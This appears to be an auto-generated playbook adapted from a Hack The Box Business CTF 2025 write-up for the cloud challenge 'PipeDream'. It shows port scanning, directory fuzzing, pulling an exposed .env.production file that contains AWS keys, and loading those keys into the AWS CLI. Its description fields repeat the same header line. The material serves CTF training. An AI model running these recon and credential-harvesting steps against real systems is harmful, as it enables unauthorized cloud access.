# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A4C07B935899F8E2`
> Repository: hackthebox/business-ctf-2025
> Original path: cloud/PipeDream/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/cloud/PipeDream/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

PipeDream ​ 24th April 2025 ​ Prepared By: MrR3boot ​ Challenge Author(s): MrR3boot ​ Difficulty: Hard ​ Classification: Official

## Concept

PipeDream ​ 24th April 2025 ​ Prepared By: MrR3boot ​ Challenge Author(s): MrR3boot ​ Difficulty: Hard ​ Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Knowledge of Web Applications
- Familiarity with Cloud Technologies (AWS)
- Understanding of CI/CD Processes
- Basic Git & Version Control Skills
- Awareness of Digital Signatures & Key Management

## Tools

nmap, ffuf, dirb, curl, netcat, file, openssl, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
rustscan -a {target_ip}

Open {target_ip}:22
Open {target_ip}:443
Open {target_ip}:5173
Open {target_ip}:8060
Open {target_ip}:9094
Open {target_ip}:43211
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** PORT      STATE SERVICE  VERSION                                                                             22/tcp    open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.9 (Ubuntu Linux; protocol 2.0)                       | ssh-hostkey:                                                                                               |   256 03:18:7f:18:28:f0:42:6e:00:7a:12:0b:14:ac:12:88 (ECDSA)                                               |_  256 d5:aa:f2:b6:fc:52:29:3c:d6:62:88:c5:ff:37:0c:3e (ED25519)                                             443/tcp   open  ssl/http nginx                                                                               |_ssl-date: TLS randomness does not represent time                                                           |_http-trane-info: Problem with XML parsing of /evox/about                                                   | http-robots.txt: 86 disallowed entries (15 shown)                                                           | / /autocomplete/users /autocomplete/projects /search                                                       | /admin /profile /dashboard /users /api/v* /help /s/ /-/profile

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
ffuf -u http://{target_ip}:5173/FUZZ -w /usr/share/wordlists/dirb/common.txt -e .json -fw 77

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://{target_ip}:5173/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/dirb/common.txt
 :: Extensions       : .json
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response words: 77
________________________________________________

package.json            [Status: 200, Size: 809, Words: 136, Lines: 33, Duration: 253ms]
package                 [Status: 200, Size: 920, Words: 58, Lines: 40, Duration: 264ms]
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
curl http://{target_ip}:5173/package.json -s | jq .
{
  "name": "vite-react-typescript-starter",
  "private": true,
  "version": "0.0.0",
  "type": "module",
  "scripts": {
    "dev": "vite",
    "build": "vite build",
    "lint": "eslint .",
    "preview": "vite preview"
  },
  ...
}
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
curl http://{target_ip}:5173/.env.production -s

# Tank System Configuration
VITE_TANK_INTERVAL=100
VITE_TANK_MAX_LEVEL=100
VITE_TANK_MIN_LEVEL=0
VITE_TANK1_START_LEVEL=0
VITE_TANK2_START_LEVEL=0
VITE_VALVE0_OPEN=true
VITE_VALVE1_OPEN=false
VITE_VALVE2_OPEN=false

# AWS Credentials - Use ONLY for local dev or if you're accessing via a proxy API
VITE_AWS_ACCESS_KEY_ID=<REDACTED_TOKEN>
VITE_AWS_SECRET_ACCESS_KEY=CGvt3Dh9s3wh+yZh+dB9CCawsXO19J+wV4KtDr04
VITE_AWS_REGION=us-east-2
VITE_DYNAMODB_TABLE_NAME=tanklevels
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
aws configure
AWS Access Key ID [None]: <REDACTED_TOKEN>
AWS Secret Access Key [None]: CGvt3Dh9s3wh+yZh+dB9CCawsXO19J+wV4KtDr04
Default region name [None]: us-east-2
Default output format [None]:
```

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `cloud/PipeDream/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/cloud/PipeDream/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
